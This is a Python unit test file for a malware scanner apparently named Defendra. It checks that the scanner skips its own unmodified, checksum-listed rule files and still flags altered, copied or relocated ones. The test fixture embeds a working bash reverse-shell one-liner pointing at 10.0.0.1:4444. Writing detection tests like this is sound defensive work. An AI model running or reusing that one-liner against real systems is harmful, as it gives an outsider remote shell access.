import hashlib
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from defendra import malware_scanner as ms
from tests.test_detectors import CFG, FakeAlerts

NOTE = b"# harmless text for a pattern test\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"


class SelfScanTests(unittest.TestCase):
    """Defendra's own shipped files contain the strings it hunts for; unmodified copies must not raise alerts."""

    def setUp(self):
        self.d = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.root = Path(self.d.name)
        (self.root / "rules").mkdir()
        self.shipped = self.root / "rules" / "patterns.txt"
        self.shipped.write_bytes(NOTE)
        digest = hashlib.sha256(NOTE).hexdigest()
        (self.root / "SHA256SUMS.txt").write_text(f"{digest}  rules/patterns.txt\n{'0' * 64}  rules/missing.txt\nnot a line\n")
        self.sc = ms.MalwareScanner(dict(CFG), FakeAlerts())
        self.sc.install_root = self.root.resolve()
        self.sc.shipped = ms.load_shipped_hashes(self.root)

    def tearDown(self):
        self.d.cleanup()

    def test_baseline_the_pattern_is_detected_anywhere_else(self):
        other = Path(tempfile.mkdtemp()) / "elsewhere.sh"
        other.write_bytes(NOTE)
        self.assertTrue(self.sc.scan_file(other))

    def test_unmodified_shipped_file_is_skipped(self):
        self.assertEqual(self.sc.scan_file(self.shipped), [])

    def test_modified_shipped_file_is_scanned_again(self):
        self.shipped.write_bytes(NOTE + b"# one more line\n")
        self.assertTrue(self.sc.scan_file(self.shipped))

    def test_new_file_in_the_install_folder_is_scanned(self):
        extra = self.root / "rules" / "dropped.sh"
        extra.write_bytes(NOTE)
        self.assertTrue(self.sc.scan_file(extra))

    def test_same_content_under_a_different_name_is_scanned(self):
        copy = self.root / "rules" / "copy.txt"
        copy.write_bytes(NOTE)                                  # identical bytes, but not a listed file
        self.assertTrue(self.sc.scan_file(copy))

    def test_listed_name_outside_the_install_folder_is_scanned(self):
        outside = Path(tempfile.mkdtemp()) / "rules" / "patterns.txt"
        outside.parent.mkdir()
        outside.write_bytes(NOTE)
        self.assertTrue(self.sc.scan_file(outside))

    def test_without_a_checksum_file_nothing_is_skipped(self):
        (self.root / "SHA256SUMS.txt").unlink()
        self.sc.shipped = ms.load_shipped_hashes(self.root)
        self.assertEqual(self.sc.shipped, {})
        self.assertTrue(self.sc.scan_file(self.shipped))

    def test_real_install_checksums_load(self):
        shipped = ms.load_shipped_hashes()
        self.assertTrue(shipped, "SHA256SUMS.txt should be present in a full copy of Defendra")
        self.assertIn("defendra/__init__.py", shipped)

    def test_checksum_file_is_watched_by_self_protection(self):
        from defendra import selfprotect
        self.assertIn("../SHA256SUMS.txt", selfprotect.code_fingerprint())


if __name__ == "__main__":
    unittest.main()
